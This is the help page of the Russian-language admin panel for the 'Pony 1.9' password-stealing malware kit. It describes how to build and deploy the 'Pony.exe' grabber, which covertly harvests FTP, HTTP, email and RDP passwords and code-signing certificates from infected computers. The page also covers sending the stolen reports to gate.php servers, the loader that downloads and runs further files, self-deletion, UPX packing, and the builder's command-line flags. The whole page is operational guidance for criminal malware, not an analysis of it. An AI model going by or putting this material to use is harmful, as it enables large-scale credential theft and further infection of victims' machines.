GDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNGDQAUUYNFAH//Z)0 0px no-repeat}#contents{width:838px;height:auto!important;min-height:350px!important;margin:20px auto 50px auto!important}#top{width:838px;height:23px;background:url(data:image/gif;base64,R0lGODlhAQAfAJEAADg5OTk5Of////f36yH5BAAAAAAALAAAAAABAB8AAAIHjA+jy+0qCgA7)0 0 repeat-x;padding:8px 10px 0 0}#top ul{float:left}#top ul li{float:left;font-size:0;line-height:0}#top ul li a{display:block;padding:0 8px;font:bold 11px/23px Arial,Helvetica,sans-serif;color:#6C6C6C;background-color:inherit;text-decoration:none}#top ul li a:hover{color:#fff;background-color:#BD0000}#top ul li a.hover{display:block;padding:0 8px;font:bold 11px/23px Arial,Helvetica,sans-serif;color:#fff;background-color:#BD0000;text-decoration:none}.pony_hdr_text{float:right;padding:5px 0px 30px 40px;font:bold 11px/16px Arial,Helvetica,sans-serif;color:#C89601;background-color:inherit;background:url(data:image/png;base64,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)0px 0px no-repeat}#help div{text-align:justify}#help ul{padding:0 14px;font:14px/20px Arial,Helvetica,sans-serif;list-style-type:circle;list-style-position:outside;margin-left:20px;text-align:justify}#help li{text-align:justify}#help h4{text-decoration:underline}.wrapper{min-height:100%;height:auto!important;height:100%;margin:0 auto -4em}.footer,.push{height:4em}#foot{width:838px;height:20px;margin:0 auto;background:url(data:image/gif;base64,R0lGODlhAQBcALMAADs7Oz09PT4+Pj8/P0FBQTo6Ojw8PEBAQEREREJCQjk5OUNDQ0VFRUZGRgAAAAAAACH5BAAAAAAALAAAAAABAFwAAAQXUKkCTBDjHJLS+gjCjE1pnmiqrmzrohEAOw==)0 0 repeat-x;padding:10px 0 0 8px}#foot ul.links{float:left;padding:0 8px 0 0}#foot ul.links li{float:left;font:normal 11px/11px Arial,Helvetica,sans-serif;color:#fff;background-color:inherit;display:block}#foot ul.links li a{color:#fff;background-color:inherit;text-decoration:none;float:left;margin:0 7px}#foot ul.links li a:hover{color:#E9E617;background-color:inherit}</style>
<meta name=referrer content=no-referrer><link rel="shortcut icon" href="data:image/x-icon;base64,AAABAAEAEBAAAAEACABoBQAAFgAAACgAAAAQAAAAIAAAAAEACAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAD///8AzP//AAD//wAAzMwAZpnMAJmZmQBmZswAAJn/ADOZzAAzZswAAJmZADMzmQAAZmYAMzNmADMzMwAAAAAAIiIiACkpKQBVVVUATU1NAEJCQgA5OTkAgHz/AFBQ/wCTANYA/+zMAMbW7wDW5+cAkKmtAAD/MwAAAGYAAACZAAAAzAAAMwAAADMzAAAzZgAAM5kAADPMAAAz/wAAZgAAAGYzAABmZgAAZpkAAGbMAABm/wAAmQAAAJkzAACZZgAAmZkAAJnMAACZ/wAAzAAAAMwzAADMZgAAzJkAAMzMAADM/wAA/2YAAP+ZAAD/zAAz/wAA/wAzADMAZgAzAJkAMwDMADMA/wD/MwAAMzMzADMzZgAzM5kAMzPMADMz/wAzZgAAM2YzADNmZgAzZpkAM2bMADNm/wAzmQAAM5kzADOZZgAzmZkAM5nMADOZ/wAzzAAAM8wzADPMZgAzzJkAM8zMADPM/wAz/zMAM/9mADP/mQAz/8wAM///AGYAAABmADMAZgBmAGYAmQBmAMwAZgD/AGYzAABmMzMAZjNmAGYzmQBmM8wAZjP/AGZmAABmZjMAZmZmAGZmmQBmZswAZpkAAGaZMwBmmWYAZpmZAGaZzABmmf8AZswAAGbMMwBmzJkAZszMAGbM/wBm/wAAZv8zAGb/mQBm/8wAzAD/AP8AzACZmQAAmTOZAJkAmQCZAMwAmQAAAJkzMwCZAGYAmTPMAJkA/wCZZgAAmWYzAJkzZgCZZpkAmWbMAJkz/wCZmTMAmZlmAJmZmQCZmcwAmZn/AJnMAACZzDMAZsxmAJnMmQCZzMwAmcz/AJn/AACZ/zMAmcxmAJn/mQCZ/8wAmf//AMwAAACZADMAzABmAMwAmQDMAMwAmTMAAMwzMwDMM2YAzDOZAMwzzADMM/8AzGYAAMxmMwCZZmYAzGaZAMxmzACZZv8AzJkAAMyZMwDMmWYAzJmZAMyZzADMmf8AzMwAAMzMMwDMzGYAzMyZAMzMzADMzP8AzP8AAMz/MwCZ/2YAzP+ZAMz/zADM//8AzAAzAP8AZgD/AJkAzDMAAP8zMwD/M2YA/zOZAP8zzAD/M/8A/2YAAP9mMwDMZmYA/2aZAP9mzADMZv8A/5kAAP+ZMwD/mWYA/5mZAP+ZzAD/mf8A/8wAAP/MMwD/zGYA/8yZAP/MzAD/zP8A//8zAMz/ZgD//5kA///MAGZm/wBm/2YAZv//AP9mZgD/Zv8A//9mACEApQBfX18Ad3d3AIaGhgCWlpYAy8vLALKysgDX19cA3d3dAOPj4wDq6uoA8fHxAPj4+ADw+/8ApKCgAICAgAAAAP8AAP8AAAD//wD/AAAA/wD/AP//AAD///8ADw8PDw8PDw8PDw8PDw8PDw8PDw8PDw8PDw8ODQ0MDw8PDw8PDw8PDw8ODQ0MCwsPDw0ODQ8PDw8PDg0MCwsLDw0OCQ4ODQ8PDg4MCwsGCw8OBA8OCwsODg0PCwYLBgsPDQQLCwsLCwcDBw8GDQsEDw8NBAsGCwoCAwMKDQsEDQ8PDwsECwcCCgoKAwkEDg8PDw8PCwEKAg8PDwMJDw8NDw8PDw8LAQIKDwoDCQ8NBA8PDw8PDwsBAgICBw4NBA8PDw8PDw8PCwEIBw4ODw8PDw8PDw8PDw8NDg4PDA8PDw8PDw8PDw8PDA4PDg8PDw8PDw8PDw8PDw8MDw8FDw8PD///AAD/wwAA/4EAAI+BAAADAQAAAAEAAAABAACAAQAAwAEAAOABAADwAQAA+AMAAPwPAAD+DwAA/k8AAP9vAAA="><meta http-equiv=content-security-policy content="default-src 'none'; font-src 'self' data:; img-src 'self' data:; style-src 'unsafe-inline'; media-src 'self' data:; script-src 'unsafe-inline' data:; object-src 'self' data:; frame-src 'self' data:;"></head>
<body>
<div class=wrapper>
 <div id=header>
 <div id=top>
 <ul>
 <li><a href=home.php class=hover>Главная</a></li>
 <li><a href=ftp.php>FTP пароли</a></li>
 <li><a href=http.php>HTTP пароли</a></li>
 <li><a href=other.php>Другие</a></li>
 <li><a href=stats.php>Статистика</a></li>
 <li><a href=loader.php>Лоадер</a></li>
 <li><a href=log.php>Логи</a></li>
 <li><a href=reports.php>Отчеты</a></li>
 <li><a href=admin.php>Управление</a></li>
 <li><a href=help.php class=hover>Помощь</a></li>
 <li><a href=index.php>Выход</a></li>
 </ul>
 <div class=pony_hdr_text>Pony 1.9</div>
 <div class=pony_bg></div>
 </div>
 <div id=contents>
﻿<h3>Система сбора паролей "Pony"</h3>
<div id=help>
<br>
<h4>Задача и цели проекта</h4>
<br>
<ul>
<li>Сбор FTP/HTTP паролей из 132+ популярных FTP-клиентов и Web-браузеров с зараженных компьютеров</li>
<li>Сбор E-mail паролей (POP3, IMAP, SMTP)</li>
<li>Сбор сертификатов для подписи исполняемых файлов и драйверов</li>
<li>Сбор паролей RDP (Remote Desktop Connection)</li>
<li>Незаметная работа приложения для пользователя</li>
<li>Минимальный размер и время работы граббера на зараженном компьютере</li>
</ul>
<br><h4>Общая информация</h4><br>
<b>Проект разбит на 3 отдельные части:</b>
<ul style=list-style-type:decimal>
<li style=text-align:left><div>Клиент "Pony.exe" - программа которую необходимо прогружать на компьютеры, она собирает и отсылает пароли на сервер.</div></li>
<li style=text-align:left><div>Билдер (PonyBuilder.exe) - набор программ для создания билда-клиента "Pony.exe".
 Билд собирается автоматически с помощью компилятора masm32, который включен в комплект.</div></li>
<li style=text-align:left><div>Набор серверных PHP скриптов - панель администратора, а также скрипт-гейт (gate.php) на который отправляются пароли.</div></li>
</ul><br>
<h4>Для сбора паролей используется нестандартный подход</h4><br>
При запуске клиента "Pony.exe" автоматически собираются пароли и данные, необходимые для дешифровки в специальные 
файлы-контейнеры, называемые "отчетами" (reports), после чего в зашифрованном виде передаются на сервер, где обрабатываются.
Каждый отчет может содержать десятки и даже сотни паролей, а также прочую вспомогательную информацию.
<br><br>
Фактически, "Pony.exe" не содержит в себе никаких алгоритмов дешифровки, а лишь простые функции
чтения данных файлов и реестра.
<br><br>
Всю работу по дешифровке паролей берет на себя Web сервер, это не ресурсоемкая операция, т.к.
большинство алгоритмов тривиальны, сервер в среднем тратит меньше 10мс (0.01 сек) на обработку
отчета с паролями.
<br><br>
<b>Положительные стороны такого подхода:</b>
<ul style=list-style-type:disc>
<li>Минимальный размер прогружаемого файла "Pony.exe"</li>
<li>Минимальное время работы на зараженном компьютере, в среднем, не превышает 1й секунды</li>
<li>Если какой-либо FTP клиент обновил только алгоритм шифрования, но хранит файлы с паролями также
 как и раньше, что характерно для большинства популярных FTP-клиентов, то нет необходимости заново 
 создавать билд и прогружать его, а лишь внести соответствующую модификацию в PHP скрипте</li>
<li>Нет шанса допустить ошибку в алгоритме дешифровки пароля и потерять FTP, отчеты на сервере можно
обработать заново, после исправления бага</li>
</ul>
<br><b>Отрицательные:</b><br>
<ul>
<li>Необходим полноценный настроенный Web сервер для дешифровки паролей, с некоторыми специфическими требованиями</li>
<li>Увеличенный трафик к серверу, для этого добавлена возможность паковать отчеты</li>
</ul>
<br><h4>Требования к Web серверу</h4><br>
<ul>
<li><b>Apache/nginx</b></li>
<li><b>PHP 5.2+</b></li>
<li><b>MySQL</b></li>
<li>Обязательные расширения для PHP 
 <ul style=margin-left:10px;list-style-type:none>
 <li><b>zlib</b> - библиотека для сжатия/распаковки данных методом deflate</li>
 <li><b>libxml</b> - библиотека для быстрой обработки XML файлов</li>
 <li><b>mysql</b> - расширение для работы с базой данных MySQL</li>
 <li><b>mhash</b> - библиотека с хеш-алгоритмами (входит в основную сборку PHP 5.3+)</li>
 <li><b>mcrypt</b> - библиотека с алгоритмами шифрования</li>
 <li><b>gmp</b> - математическая библиотека для работы с большими числами</li>
 <li><b>iconv, mbstring</b> - расширения для конвертации multibyte (UTF-8, ...) строк</li>
 <li><b>gd</b> - графическая библиотека, используется для построения графиков</li>
 <li><b>curl</b> - расширение для работы с сетью</li>
 <li><b>pcre</b> - библиотека алгоритмов для работы с регулярными выражениями</li>
 <li><b>json</b> - библиотека для декодирования JSON строк</li>
 <li><b>zip</b> - библиотека для работы с zip архивами</li>
 </ul>
 </li>
<li>Необязательные расширения для PHP
 <ul style=margin-left:10px;list-style-type:none>
 <li><b>sqlite3</b> - необходим как класс (PHP 5.3+), или как драйвер PDO (PHP 5.2+), иначе некоторые пароли дешифрованы не будут</li>
 </ul>
</li>
</ul>
<br>
Набор серверных скриптов не привязан к корневой папке и может быть перемещен в любую вам удобную.
В рабочей папке необходимо создать директорию "<b>temp</b>" и дать ей права на чтение, запись и исполнение (chmod 777).
Название папки "temp" можно переопределить в файле настроек "config.php".
<br><br>
Пример сборки PHP:<br>
<small>Configure Command './configure' '--enable-mbstring=all' '--with-zlib' '--with-iconv' '--with-gd' '--with-curl' '--with-pcre-regex' '--with-gmp' '--with-mhash' '--with-mcrypt' '--with-mysql' '--with-libxml-dir' '--prefix=/opt/php' '--with-sqlite3' '--with-freetype-dir' '--enable-gd-native-ttf' '--with-png-dir' '--with-jpeg-dir' '--enable-zip'.
</small>
<br><br><h4>Серверная часть (админка)</h4>
<br><b>Комплект поставки:</b><br>
<ul>
<li> Файл <b>"config.php"</b> - содержит базовые настройки необходимые для корректной работы PHP скриптов админки.
 Внутри файла необходимо прописать параметры MySQL сервера, выбрать пароль для дешифровки отчетов, указать
 папку для работы с временными файлами.</li>
<li> Файл <b>"setup.php"</b> - скрипт автоматической установки, необходимо запустить для первичной настройки панели
 администратора, после чего можно удалить.
 Этот скрипт создает необходимые таблицы MySQL, устанавливает логин и пароль администратора.
 Перед запуском <b>"setup.php"</b> следует прописать параметры MySQL сервера в файле <b>"config.php"</b>.
 Чтобы повторить автоматическую настройку панели, нужно сперва удалить все таблицы с префиксом 
 <b>"pony_"</b> из базы данных MySQL.</li>
<li> Файл <b>"gate.php"</b> - скрипт-гейт, который принимает отчеты с паролями от "Pony.exe".</li>
<li> Файл <b>"admin.php"</b> - основной управляющий скрипт панели администратора.</li>
<li> Папка <b>"temp"</b> - папка для работы с временными файлами и шаблонами Smarty, необходимо установить права на чтение, запись и исполнение (chmod 777).</li>
<li> Папка <b>"includes"</b> - набор вспомогательных файлов.</li>
</ul>
<br><h4>Функции админки</h4><br>
<ul>
<li><b>Главная</b> - общая информация о текущей работе сервера.</li>
<li><b>Список FTP</b> - здесь можно скачать или очистить списки полученных FTP/SFTP.</li>
<li><b>Список HTTP</b> - здесь можно скачать или очистить списки полученных HTTP/HTTPS.</li>
<li><b>Другие</b> - здесь можно скачать или очистить списки полученных сертификатов, RDP, E-mail.</li>
<li><b>Статистика</b> - текущая статистика по собранным данным, необходимо учесть, что очистка списка FTP/отчетов обнулит статистику.</li>
<li><b>Домены</b> - на этой странице можно добавить резервные домены граббера для оперативной проверки на доступность.</li>
<li><b>Логи</b> - здесь можно увидеть критические ошибки и уведомления сервера.</li>
<li><b>Отчеты</b> - список текущих отчетов с паролями.</li>
<li><b>Управление</b> - настройки сервера, а также управление учетными записями.</li>
<li><b>Помощь</b> - файл помощи.</li>
<li><b>Выход</b> - завершить работу с админкой.</li>
</ul>
<br><h4>Разграничение прав пользователей админки</h4><br>
Пользователи делятся на два типа:
<ul style=list-style-type:decimal>
<li style=text-align:left><div><b>Администратор (admin)</b> - может делать абсолютно все: удалять/добавлять новых пользователей, менять настройки сервера (пароль шифрования отчетов), менять привилегии/пароли других пользователей, очищать списки с паролями. Администратор может быть только один.</div></li>
<li style=text-align:left><div><b>Пользователь (user)</b> - в зависимости от привилегий может либо только просматривать данные (<b>user_view_only</b>), либо просматривать и чистить списки FTP/SFTP/отчеты/логи (<b>user_all</b>). Пользователь может изменить свой пароль. Пользователь не увидит дополнительный функционал, доступный лишь администратору.</div></li>
</ul>
<br><h4>Дополнительная информация</h4><br>
<ul>
<li>Каждый получаемый отчет содержит в себе дополнительную информацию:
 <ul>
 <li><b>OS</b> - версия операционной системы Windows.</li>
 <li><b>IP</b> - IP адрес отправителя.</li>
 <li><b>HWID</b> - уникальный идентификатор пользователя, не меняется со временем. По этому идентификатору можно найти все отчеты с определенного компьютера.</li>
 <li><b>Privileges</b> - с какими правами (User/Admin) был запущен процесс "Pony.exe".</li>
 <li><b>Architecture</b> - x86/x64 архитектура микропроцессора, на котором был запущен процесс "Pony.exe".</li>
 <li><b>Version</b> - версия клиента "Pony.exe".</li>
 </ul>
</li>
<li>Очистка списка отчетов и FTP/SFTP обнуляет статистику (диаграммы и текстовые данные).</li>
<li>Одинаковые отчеты с паролями в базу данных не импортируются, если будет получен дубликат, в логах появится соответствующее уведомление.</li>
<li>Импорт отчетов с паролями через "gate.php" происходит в два этапа:
 <ul style=list-style-type:decimal>
 <li style=text-align:left><div>Полученный отчет импортируется в базу данных MySQL. Только при успешном импорте в БД гейт вернет положительный ответ клиенту "Pony.exe" для предотвращения отсылки паролей на следующие (резервные) домены.</div></li>
 <li style=text-align:left><div>Отчет обрабатывается (парсится), после чего найденные FTP добавляются в БД, а отчету прописывается статус "обработан".</div></li>
 </ul>
 Если отчет получил статус "не обработан", значит либо сервер перегружен (превышено максимальное время работы скрипта), либо при парсинге скрипт вылетел с критической ошибкой.
 В любом случае, отчет потерян не будет.</li>
<li>Если системой пользуются несколько пользователей, необходимо заходить под разными аккаунтами, иначе будет постоянно всплывать окно авторизации.</li>
<li>После очистки списков, данные в БД MySQL не всегда удаляются физически (особенно это касается логов), поэтому необходимо периодически запускать оптимизацию (сжатие) таблиц.</li>
<li>Оптимизацию (сжатие) таблиц MySQL лучше производить, когда нет большой нагрузки на базу данных, т.е. клиент "Pony.exe" не шлет активно пароли.</li>
</ul>
<br><h4>Билдер "PonyBuilder.exe"</h4><br>
Задача билдера - настроить и скомпилировать клиент "Pony.exe", который необходимо прогружать на зараженные компьютеры.<br>
<br>
<b>Комплект поставки:</b><br>
<ul>
<li>Папка <b>"masm32"</b> - компилятор Microsoft Macro Assembler (MASM).</li>
<li>Папка <b>"PonySrc"</b> - исходный код на языке MASM программы-клиента (граббера) "Pony.exe".</li>
<li>Папка <b>"BuilderSrc"</b> - исходный код на языке Delphi 7 вспомогательной программы-билдера "PonyBuilder.exe".</li>
<li>Файл <b>"PonyBuilder.exe"</b> - программа-билдер для клиента "Pony.exe".</li>
<li>Файл <b>"Help.txt"</b> - файл помощи.</li>
<li>Файл <b>"build.bat"</b> - скрипт используемый билдером для компиляции билда из исходников "PonySrc".</li>
<li>Файл <b>"Pony.ico"</b> - иконка прикрепляемая к "Pony.exe" при компиляции, если в билдере выбрана соответсвующая опция.</li>
</ul>
<br><b>Интерфейс разделен на 4 закладки:</b><br><br>
<ul style=list-style-type:decimal>
<li><b><u>Билдер</u></b>
 <ul>
 <li>
 Текстовое поле <b>"Список доменов для отправки паролей"</b> - здесь можно прописать список URL гейтов для отправки паролей.
 Каждая строка - отдельный URL, к примеру: <i>http://somedomain.com/dir/gate.php</i>
 Можно добавить неограниченное количество строк (URL), один и тот же URL можно добавить несколько раз.
 Домен может содержать информацию о порте подключения, к примеру: <i>http://privatedomain.com:8080/gate.php</i>.
 Протокол <i>https://</i> на данный момент не поддерживается.<br>
 "Pony.exe" будет пытаться подключиться и отправить отчет с паролями по списку, если данные будет успешно доставлены,
 программа немедленно завершит работу без попыток подключения к остальным URL.
 </li>
 <li>Кнопка <b>"Выбрать иконку"</b> позволяет установить иконку для компилируемого файла, поддерживается только формат *.ico.</li>
 <li>Кнопка <b>"Создать билд"</b> компилирует файл "Pony.exe" с заданными настройками.</li>
 </ul>
</li>
<li><b><u>Лоадер</u></b>
 <ul>
 <li>
 Простой лоадер (загрузчик файлов). После сбора паролей с указанных линков (URL) будут загружены и запущены файлы.
 URL задаются таким же образом, как и список доменов для отправки паролей.
 В нижней части закладки можно задать следующие опции:
 <ul>
 <li> Активировать лоадер - включить работу лоадера, иначе файлы загружаться не будут.</li>
 <li> Не запускать одинаковые файлы дважды - после успешного запуска скачанного файла в реестр будет добавлено контрольное значение
 (хеш) данных файла, после чего, при повторной загрузке, дубликат запущен не будет.</li>
 </ul>
 </li>
 </ul>
</li>
<li><b><u>Настройки</u></b>
 <ul>
 <li>Для того, чтобы увидеть все настройки, нужно активировать опцию <b>"Показать продвинутые настройки"</b> в главном меню.</li>
 <li><b>Сжимать</b> - сжимать отчеты с помощью библиотеки aPLib, прибавляет около 5Кб к размеру исполняемого файла,
 хорошо пакует текстовые данные перед отправкой, настоятельно рекомендуется использовать, сильно снижает трафик
 к серверу.</li>
 <li><b>Шифровать</b> - шифровать отчеты алгоритмом RC4.</li>
 <li><b>Пароль шифрования</b> - пароль, которым шифруются отчеты, аналогичный пароль необходимо установить в настройках сервера.</li>
 <li><b>Сохранять отчеты на диск (для отладки)</b> - при запуске "Pony.exe", после того как были собраны пароли, в той же папке 
 где был запущен исполняемый файл, будет создан файл "out.bin", это контейнер с паролями в таком виде, в каком он отправляется 
 на сервер для последующей обработки (дешифровки).</li>
 <li><b>Отсылать пустые отчеты (для статистики)</b> - обычно, если ни одного пароля не найдено, клиент "Pony.exe" ничего отправлять
 серверу не будет, но иногда полезно включение данной опции для получения статистики о количестве успешных запусков "Pony.exe".</li>
 <li><b>Режим отладки</b> - снимает перехватчик исключений, использовать исключительно в целях отладки.</li>
 <li><b>Отсылать только новые отчеты</b> - если опция не активирована, тогда дублирующие отчеты с паролями отсылаться не будут.</li>
 <li><b>Самоудаление</b> - запущенный файл "Pony.exe" будет удален после того как завершит свою работу.</li>
 <li><b>Добавить иконку</b> - прикрепить выбранную иконку к компилируемому файлу.</li>
 <li><b>Паковать билд с помощью UPX</b> - сжать исполняемый файл "Pony.exe" после компиляции.</li>
 <li><b>Количество попыток отправить отчет</b> - сколько раз пытаться отправить отчет при неуспешной передаче, рекомендуется указать минимум 2 попытки.</li>
 <li><b>Вариант сборки:</b>
 <ul>
 <li><b>Exe-файл</b> - обычный исполняемый файл Windows (*.exe)</li>
 <li><b>Dll-файл</b> - вариант сборки в виде .dll библиотеки, она абсолютно автономна, для отработки необходимо вызвать из вашего проекта лишь API-функцию LoadLibrary(), т.е. URL для отправки паролей
 и все настройки вшиваются в сам .dll файл. В папке DllTest лежит простой пример использования-тестирования, в эту же папку необходимо положить файл Pony.dll, после чего запустить файл DllTest.exe,
 который в свою очередь вызывает LoadLibrary() для .dll библиотеки.</li>
 </ul>
 </li>
 <li>В списке <b>"Доступные модули дешифровки"</b> можно исключить из билда ненужные дешифровщики паролей, это уменьшит размер билда.</li>
 </ul>
</li>
<li><b><u>Скин</u></b>
 <ul>
 <li>На этой закладке можно выбрать понравившийся скин (шкурку) билдера.</li>
 </ul>
</li>
</ul>
<br><h4>Запуск билдера с командной строки</h4><br>
Доступны следующие аргументы командной строки билдера:<br><br>
<ul>
<li><b>-PACK_REPORT</b> - сжимать отчеты</li>
<li><b>-ENCRYPT_REPORT</b> - шифровать отчеты, если пароль шифрования не задан, то по умолчанию будет указан "Mesoamerica"</li>
<li><b>-REPORT_PASSWORD=</b> - пароль шифрования, к примеру: -REPORT_PASSWORD=Mesoamerica</li>
<li><b>-SAVE_REPORT</b> - сохранять отчеты на диск (для отладки)</li>
<li><b>-ENABLE_DEBUG_MODE</b> - режим отладки</li>
<li><b>-SEND_MODIFIED_ONLY</b> - отсылать только новые отчеты</li>
<li><b>-SELF_DELETE</b> - активировать самоудаление</li>
<li><b>-SEND_EMPTY_REPORTS</b> - отсылать пустые отчеты</li>
<li><b>-ADD_ICON</b> - прикрепить иконку из файла Pony.ico</li>
<li><b>-UPX</b> - паковать билд с помощью UPX</li>
